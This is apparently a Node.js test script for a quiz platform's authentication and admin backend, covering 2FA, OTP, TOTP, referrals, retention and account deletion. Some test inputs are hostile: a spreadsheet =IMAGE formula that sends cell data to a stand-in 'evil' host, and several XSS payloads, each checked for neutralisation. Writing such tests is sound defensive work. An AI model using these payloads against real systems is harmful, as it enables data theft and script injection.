const { call, ok, book, sent, cacheStore, done, nodeCrypto } = require('./backend-harness.cjs');
const clearCache = () => { for (const k of Object.keys(cacheStore)) delete cacheStore[k]; };
const rowOf = (em) => book.EmailVerifications.rows.find(x => x[0] === em);
// v3.48 admin 2FA: password → emailed code → session
const adminLogin = (email, pw) => {
  const a = call({type:'verifyCode', email, code:pw, method:'password'});
  if (!a.otpRequired) return a;
  return call({type:'verifyCode', email, code:String(rowOf(email.trim().toLowerCase())[1])});
};
// v3.48 Create Admin confirmation code (fresh, single use)
const SUPER = 'admin@cprecnepal.org.np';
const actionCode = (tok) => { delete cacheStore['aotpts_' + SUPER]; call({type:'sendAdminActionCode', email:SUPER, token:tok}); return cacheStore['aotp_' + SUPER]; };
ok('diagnose boots & creates sheets', call({type:'diagnose'}).success);
book.AdminSettings.appendRow(['admin@cprecnepal.org.np','Super','Active','Admin','', "'secret99", new Date()]);
book.EmailVerifications.appendRow(['admin@cprecnepal.org.np','', 'Verified', '', '', 0, '', 'No','', 'Admin','Super','','','', '', '', '', '', 'ADMI1111', 0]);
book.EmailVerifications.appendRow(['Legacy@Gmail.com','', 'Verified', '', '', 0, '', 'No','', 'User','Leg','','','', '', '', '', '', 'LEGA2222', 0]);

// auth bypasses closed
ok('empty password rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:'', method:'password'}).success);
ok('empty code rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:''}).success);
ok('missing code param rejected', !call({type:'verifyCode', email:'legacy@gmail.com'}).success);
ok('whitespace code rejected', !call({type:'verifyCode', email:'legacy@gmail.com', code:'  '}).success);
clearCache();
ok('addAdminUser without token rejected', !call({type:'addAdminUser', email:'admin@cprecnepal.org.np', newEmail:'evil@x.com', role:'Admin', password:'hackhack'}).success);
ok('no admin row created by attacker', !book.AdminSettings.rows.some(r=>r[0]==='evil@x.com'));

let r = call({type:'verifyCode', email:' Admin@CPRECnepal.org.np ', code:'secret99', method:'password'});
ok('admin password alone gives NO session (2FA)', !r.success && r.otpRequired && !r.token, r);
ok('admin 2FA code emailed', sent.length===1 && /admin sign-in code/.test(sent[0].sub));
ok('admin code-only login (no password step) refused', (() => { delete cacheStore['pw2fa_' + SUPER]; return !call({type:'verifyCode', email:SUPER, code:String(rowOf(SUPER)[1])}).success; })());
ok('admin sendCode (OTP-only) refused', call({type:'sendCode', email:SUPER}).adminPasswordRequired === true);
r = adminLogin(' Admin@CPRECnepal.org.np ', 'secret99');
ok('super admin password + code login (case/space-insensitive email)', r.success && r.role==='Admin', r);
const adminTok = r.token;
ok('2FA code is one-time', !call({type:'verifyCode', email:SUPER, code:'000000'}).success && rowOf(SUPER)[1]==='');
sent.length = 0;

ok('register without accepting terms rejected (QA F-02)', !call({type:'registerUser', email:'Student@Gmail.com'}).success);
r = call({type:'registerUser', acceptTerms:'yes', termsVersion:'3.48', email:'Student@Gmail.com', ip:'=IMAGE("https://evil/?"&A2)', location:'<img src=x onerror=alert(1)>', referralCode:'admi1111'});
ok('register ok', r.success, r);
const pend = book.PendingRequests.rows[1];
ok('pending email normalised', pend[1]==='student@gmail.com', pend);
ok('formula injection neutralised', String(pend[2]).startsWith('=IMAGE'), pend[2]);
ok('terms acceptance recorded', /^Yes · v3\.48 · \d{4}-/.test(String(pend[6])), pend[6]);
ok('duplicate register (case variant) blocked', !call({type:'registerUser', acceptTerms:'yes', email:'STUDENT@gmail.com'}).success);
r = call({type:'approveUser', email:'admin@cprecnepal.org.np', token:adminTok, targetEmail:'student@gmail.com'});
ok('approve ok + mail sent', r.success && sent.length===1, r);
ok('approval mail has signature', sent[0].o.htmlBody.includes('Warm Regards') && sent[0].plain.includes('Support Team'));
ok('referral credited at approval', Number(book.EmailVerifications.rows[1][19])===1, book.EmailVerifications.rows[1]);
const code = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
ok('wrong code rejected', !call({type:'verifyCode', email:'student@gmail.com', code:'000000'}).success);
r = call({type:'verifyCode', email:'STUDENT@gmail.com', code});
ok('right code accepted', r.success && r.email==='student@gmail.com', r);
const stuTok = r.token;
ok('code is one-time (replay rejected)', !call({type:'verifyCode', email:'student@gmail.com', code}).success);
clearCache();

book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1] = 123456;
for (let i=0;i<5;i++) call({type:'verifyCode', email:'student@gmail.com', code:String(100000+i)});
ok('locked after 5 failures', !call({type:'verifyCode', email:'student@gmail.com', code:'123456'}).success);
ok('guessed-at code burned', book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]==='');
clearCache();

ok('weak password rejected (TC-AUTH-05)', !call({type:'updateProfile', email:'student@gmail.com', token:stuTok, newPassword:'123456'}).success);
r = call({type:'updateProfile', email:'student@gmail.com', token:stuTok, fullName:'=HYPERLINK("x")', phone:'0981234567', newPassword:'abc12345'});
ok('updateProfile ok', r.success, r);
const urow = book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com');
ok('name stored as text', urow[10]==='=HYPERLINK("x")', urow[10]);
ok('phone keeps leading zero', urow[16]==='0981234567', urow[16]);
r = call({type:'verifyCode', email:'student@gmail.com', code:'abc12345', method:'password'});
ok('student password login works (no 2FA for non-admins)', r.success && r.role==='User', r);
const stuTok2 = r.token;
ok('old token invalid after new login', !call({type:'getProfile', email:'student@gmail.com', token:stuTok}).success);
ok('getProfile ok', call({type:'getProfile', email:'Student@gmail.com', token:stuTok2}).success);

ok('saveScore without token rejected', !call({type:'saveScore', email:'student@gmail.com', score:'5', total:'5', percentage:'100'}).success);
ok('saveScore with token ok', call({type:'saveScore', email:'student@gmail.com', token:stuTok2, subject:'Pharmacy', score:'4', total:'5', percentage:'80'}).success);
r = call({type:'getHistory', email:'student@gmail.com', token:stuTok2});
ok('history returns own score', r.success && r.history.length===1 && r.history[0].score===4, r);

ok('applyReferral without token rejected', !call({type:'applyReferral', email:'student@gmail.com', code:'ADMI1111'}).success);
ok('second referral rejected', !call({type:'applyReferral', email:'student@gmail.com', token:stuTok2, code:'LEGA2222'}).success);
ok('empty referral code rejected', !call({type:'applyReferral', email:'student@gmail.com', token:stuTok2, code:''}).success);
// a fresh user can apply once (lowercase code accepted)
clearCache();
const legTok = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'legacy@gmail.com', role:'User', password:'legacypw', otp:actionCode(adminTok)}) && call({type:'verifyCode', email:'legacy@gmail.com', code:'legacypw', method:'password'}).token;
r = call({type:'applyReferral', email:'legacy@gmail.com', token:legTok, code:'admi1111'});
ok('first referral applies (case-insensitive code)', r.success, r);
ok('self-referral blocked', !call({type:'applyReferral', email:'legacy@gmail.com', token:legTok, code:'LEGA2222'}).success);

r = call({type:'uploadAvatar', email:'student@gmail.com', token:stuTok2, base64Data:'QUJD', mimeType:'x" onerror="alert(1)'});
ok('avatar mime forced to image/jpeg', r.success && r.url==='data:image/jpeg;base64,QUJD', r);
ok('avatar non-base64 rejected', !call({type:'uploadAvatar', email:'student@gmail.com', token:stuTok2, base64Data:'"><script>', mimeType:'image/png'}).success);

ok('addAdminUser without confirmation code rejected', !call({type:'addAdminUser', email:SUPER, token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'Admin', password:'staffpw1'}).success);
let ac = actionCode(adminTok);
ok('confirmation code emailed to super admin', !!ac && sent.some(m => m.to===SUPER && /admin confirmation code/.test(m.sub)));
ok('wrong confirmation code rejected', !call({type:'addAdminUser', email:SUPER, token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'Admin', password:'staffpw1', otp:'000000'}).success);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'Staff@CPRECnepal.org.np', fullName:'Staff', role:'Admin', password:'staffpw1', otp:ac});
ok('addAdminUser with token + code ok', r.success, r);
ok('confirmation code single-use', !call({type:'addAdminUser', email:SUPER, token:adminTok, newEmail:'other@cprecnepal.org.np', role:'Admin', password:'otherpw1', otp:ac}).success);
ok('Create Admin audited', book.AuditLog.rows.some(x => x[2]==='createAccount' && x[3]==='staff@cprecnepal.org.np' && x[1]===SUPER));
const srow = book.EmailVerifications.rows.find(x=>x[0]==='staff@cprecnepal.org.np');
ok('new admin row columns correct', srow && srow[5]===0 && srow[6]==='' && srow[9]==='Admin' && srow[14]==='staffpw1', srow);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'User', password:'staffpw2', otp:actionCode(adminTok)});
ok('re-adding updates instead of duplicating', r.success && book.EmailVerifications.rows.filter(x=>x[0]==='staff@cprecnepal.org.np').length===1 && book.AdminSettings.rows.filter(x=>x[0]==='staff@cprecnepal.org.np').length===1, r);
r = call({type:'addAdminUser', email:'admin@cprecnepal.org.np', token:adminTok, newEmail:'staff@cprecnepal.org.np', role:'Admin', password:'staffpw2', otp:actionCode(adminTok)});
ok('staff admin password alone gives no session', !call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:'staffpw2', method:'password'}).token);
clearCache();
const st = adminLogin('staff@cprecnepal.org.np', 'staffpw2');
ok('admin (non-super) can log in with password + code', st.success && st.role==='Admin', st);
ok('non-super admin cannot request action codes', !call({type:'sendAdminActionCode', email:'staff@cprecnepal.org.np', token:st.token}).success);
ok('non-super admin cannot add admins', !call({type:'addAdminUser', email:'staff@cprecnepal.org.np', token:st.token, newEmail:'x@y.com', password:'abcdefgh1'}).success);
ok('admin endpoint works for staff admin', call({type:'getUsers', email:'staff@cprecnepal.org.np', token:st.token}).success);
ok('admin endpoint rejects student', !call({type:'getUsers', email:'student@gmail.com', token:stuTok2}).success);

book.MCQs.rows.length = 1;
r = call({type:'addMCQ', email:'admin@cprecnepal.org.np', token:adminTok, subject:'Pharmacy', college:'Set 1', qnumber:'1', question:'-ve charge carrier?', optionA:'+1', optionB:'-1', optionC:'0', optionD:'=2', answer:'B'});
ok('addMCQ ok', r.success, r);
ok('getMCQs anonymous rejected', !call({type:'getMCQs'}).success);
ok('addMCQ audited with snapshot', (() => { const a = book.AuditLog.rows.filter(x => x[2]==='addMCQ').pop(); return a && a[3]==='1' && JSON.parse(a[4]).question==='-ve charge carrier?'; })());
r = call({type:'getMCQs', email:'student@gmail.com', token:stuTok2});
ok('MCQ text with leading - + = preserved', r.mcqs.length===1 && r.mcqs[0].q==='-ve charge carrier?' && r.mcqs[0].options.join('|')==='+1|-1|0|=2', r.mcqs);
ok('deleteMCQ ok', call({type:'deleteMCQ', email:'admin@cprecnepal.org.np', token:adminTok, qnumber:'1'}).success);
ok('deleteMCQ audited with full row snapshot', (() => { const a = book.AuditLog.rows.filter(x => x[2]==='deleteMCQ').pop(); const j = a && JSON.parse(a[4]); return j && j.Question==='-ve charge carrier?' && j.OptionD==='=2' && a[1]===SUPER; })());
ok('student cannot deleteMCQ (TC-RBAC-04)', !call({type:'deleteMCQ', email:'student@gmail.com', token:stuTok2, qnumber:'1'}).success);

clearCache();
book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[3] = '';
r = call({type:'sendCode', email:'Student@gmail.com'});
ok('sendCode ok', r.success, r);
ok('sendCode throttled within 60s', !call({type:'sendCode', email:'student@gmail.com'}).success);
ok('sendCode unknown email', !call({type:'sendCode', email:'nobody@gmail.com'}).success);
const otp = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
cacheStore['otpsent_student@gmail.com'] = String(Date.now() - 11 * 60000);
ok('OTP expires after 10 minutes (TC-AUTH-03)', /expired/.test(call({type:'verifyCode', email:'student@gmail.com', code:otp}).message || ''));
book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[3] = '';
call({type:'sendCode', email:'student@gmail.com'});
const otp2 = String(book.EmailVerifications.rows.find(x=>x[0]==='student@gmail.com')[1]);
ok('OTP login', call({type:'verifyCode', email:'student@gmail.com', code:otp2}).success);
ok('toggleBlock + blocked login refused', call({type:'toggleBlock', email:'admin@cprecnepal.org.np', token:adminTok, targetEmail:'Student@gmail.com'}).success && !call({type:'verifyCode', email:'student@gmail.com', code:'123456', method:'password'}).success);
// ---- v3.50 login smoothness ----
call({type:'toggleBlock', email:'admin@cprecnepal.org.np', token:adminTok, targetEmail:'Student@gmail.com'}); // unblock
clearCache();
rowOf('student@gmail.com')[3] = new Date(); rowOf('student@gmail.com')[2] = 'Verified'; rowOf('student@gmail.com')[1] = '';
r = call({type:'sendCode', email:'student@gmail.com'});
ok('recent sign-in does not block requesting a code', r.success, r);
r = call({type:'sendCode', email:'student@gmail.com'});
ok('resend within 60 s → cooldown + seconds left (code still valid)', !r.success && r.cooldown === true && r.wait > 0 && r.wait <= 60, r);
const spaced = String(rowOf('student@gmail.com')[1]).replace(/^(\d{3})(\d{3})$/, '$1 $2');
r = call({type:'verifyCode', email:'student@gmail.com', code:spaced});
ok('code pasted as "123 456" accepted', r.success, r);
clearCache();
r = call({type:'verifyCode', email:'student@gmail.com', code:' abc12345 ', method:'password'});
ok('password with stray spaces accepted', r.success, r);
ok('wrong password still rejected', !call({type:'verifyCode', email:'student@gmail.com', code:'abc1234', method:'password'}).success);
ok('spaces-only password rejected', !call({type:'verifyCode', email:'student@gmail.com', code:'   ', method:'password'}).success);
clearCache();
// ---- v3.49 ----
const b32d = (str) => { const A = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567'; let bits = 0, val = 0; const out = []; for (const c of str) { val = (val << 5) | A.indexOf(c); bits += 5; if (bits >= 8) { out.push((val >>> (bits - 8)) & 255); bits -= 8; } } return Buffer.from(out); };
const totp = (secret, off = 0) => { const b = Buffer.alloc(8); b.writeBigUInt64BE(BigInt(Math.floor(Date.now() / 30000) + off)); const h = nodeCrypto.createHmac('sha1', b32d(secret)).update(b).digest(); const o = h[19] & 15; return String((((h[o] & 127) << 24) | (h[o + 1] << 16) | (h[o + 2] << 8) | h[o + 3]) % 1000000).padStart(6, '0'); };

// busy lock: writes refused (retryable), reads still served
global.__lockFree = false;
ok('write refused with busy flag when lock is taken', call({type:'saveScore', email:'student@gmail.com', token:'x', score:'1', total:'1', percentage:'100'}).busy === true);
ok('read still served when lock is taken', call({type:'getMCQs'}).busy !== true);
global.__lockFree = true;

// retention purge
const old = new Date(Date.now() - 200 * 86400000), fresh = new Date();
book.CodeBackups.rows.splice(1, 0, ['old@x.com', 1, old, '', '', '']);
book.DeniedLogins.rows.splice(1, 0, [old, '', '', 'Not Registered: old@x.com']);
book.UserActivity.rows.splice(1, 0, [old, 'old@x.com', 'Login', '', '', '']);
book.UserActivity.rows.push([fresh, 'new@x.com', 'Login', '', '', '']);
book.PendingRequests.rows.splice(1, 0, [old, 'oldreq@x.com', '1.2.3.4', 'Kathmandu', 'Approved', '', 'Yes']);
delete cacheStore['purge_ts']; call({type:'diagnose'});
ok('old security logs purged (30/90/180 days)', !book.CodeBackups.rows.some(r => r[0]==='old@x.com') && !book.DeniedLogins.rows.some(r => String(r[3]).includes('old@x.com')) && !book.UserActivity.rows.some(r => r[1]==='old@x.com'));
const oldReq = book.PendingRequests.rows.find(r => r[1]==='oldreq@x.com');
ok('old request IP/location blanked, consent kept', oldReq && oldReq[2]==='' && oldReq[3]==='' && oldReq[6]==='Yes');
ok('recent logs kept', book.UserActivity.rows.some(r => r[1]==='new@x.com'));

// self-service: fresh user registered via a referral
clearCache();
call({type:'registerUser', acceptTerms:'yes', email:'del@gmail.com', referralCode:'ADMI1111'});
call({type:'approveUser', email:SUPER, token:adminTok, targetEmail:'del@gmail.com'});
const refBefore = Number(rowOf(SUPER)[19]);
const delTok = call({type:'verifyCode', email:'del@gmail.com', code:String(rowOf('del@gmail.com')[1])}).token;
call({type:'saveScore', email:'del@gmail.com', token:delTok, subject:'Pharmacy', score:'3', total:'5', percentage:'60'});
r = call({type:'exportMyData', email:'del@gmail.com', token:delTok});
ok('export: own data, history, referrer, consent', r.success && r.data.account.email==='del@gmail.com' && r.data.quizHistory.length===1 && r.data.referredBy===SUPER && /^Yes/.test(r.data.registration.termsAccepted), r);
ok('export never contains secrets', !/password"\s*:\s*"|token|"code"/i.test(JSON.stringify(r.data).replace(/hasPassword/g, '')) );
ok('export requires session', !call({type:'exportMyData', email:'del@gmail.com'}).success);
r = call({type:'removeMyReferral', email:'del@gmail.com', token:delTok});
ok('referral link removed + referrer un-credited', r.success && r.removed===1 && Number(rowOf(SUPER)[19])===refBefore - 1 && !book.Referrals.rows.some(x => x[2]==='del@gmail.com'), r);
ok('admin cannot self-delete', !call({type:'requestAccountDeletion', email:SUPER, token:adminTok}).success);
ok('deletion code requested', call({type:'requestAccountDeletion', email:'del@gmail.com', token:delTok}).success && !!cacheStore['del_del@gmail.com']);
ok('wrong deletion code rejected', !call({type:'deleteMyAccount', email:'del@gmail.com', token:delTok, code:'000000'}).success && !!rowOf('del@gmail.com'));
r = call({type:'deleteMyAccount', email:'del@gmail.com', token:delTok, code:cacheStore['del_del@gmail.com']});
ok('account + data erased', r.success && !rowOf('del@gmail.com') && !book.QuizHistory.rows.some(x => x[1]==='del@gmail.com') && !book.PendingRequests.rows.some(x => x[1]==='del@gmail.com') && !book.UserActivity.rows.some(x => x[1]==='del@gmail.com'), r);
ok('deletion audited without the email', book.AuditLog.rows.some(x => x[2]==='deleteAccount' && /^sha256:[0-9a-f]{64}$/.test(x[3])) && !book.AuditLog.rows.some(x => String(x[3]).includes('del@gmail.com')));

// authenticator app (TOTP) for admins
clearCache();
const st2 = adminLogin('staff@cprecnepal.org.np', 'staffpw2');
ok('student cannot set up TOTP', !call({type:'totpSetup', email:'student@gmail.com', token:stuTok2}).success);
r = call({type:'totpSetup', email:'staff@cprecnepal.org.np', token:st2.token});
ok('TOTP setup returns secret + otpauth URI', r.success && /^[A-Z2-7]{32}$/.test(r.secret) && r.uri.startsWith('otpauth://totp/'), r);
const sec = r.secret;
ok('wrong TOTP confirm rejected', !call({type:'totpConfirm', email:'staff@cprecnepal.org.np', token:st2.token, code:'000000'}).success);
ok('TOTP confirm with app code', call({type:'totpConfirm', email:'staff@cprecnepal.org.np', token:st2.token, code:totp(sec)}).success && rowOf('staff@cprecnepal.org.np')[20]===sec);
ok('profile shows totpEnabled, never the secret', (() => { const p = call({type:'getProfile', email:'staff@cprecnepal.org.np', token:st2.token}).profile; return p.totpEnabled === true && !JSON.stringify(p).includes(sec); })());
clearCache(); sent.length = 0;
r = call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:'staffpw2', method:'password'});
ok('TOTP admin: password → app code requested, no email sent', r.otpRequired && r.totp && sent.length===0, r);
ok('TOTP admin: email-style random code rejected', !call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:'123456'}).success);
const tcode = totp(sec, 1);
r = call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:tcode});
ok('TOTP admin: password + app code → session', r.success && r.role==='Admin', r);
call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:'staffpw2', method:'password'});
ok('TOTP code cannot be replayed', !call({type:'verifyCode', email:'staff@cprecnepal.org.np', code:tcode}).success);
ok('TOTP disable needs a valid code', !call({type:'totpDisable', email:'staff@cprecnepal.org.np', token:r.token, code:'000000'}).success);

ok('diagnose reports version', call({type:'diagnose'}).version === '3.50');
ok('unknown type handled', call({type:'nope'}).message==='Invalid Request');
done();
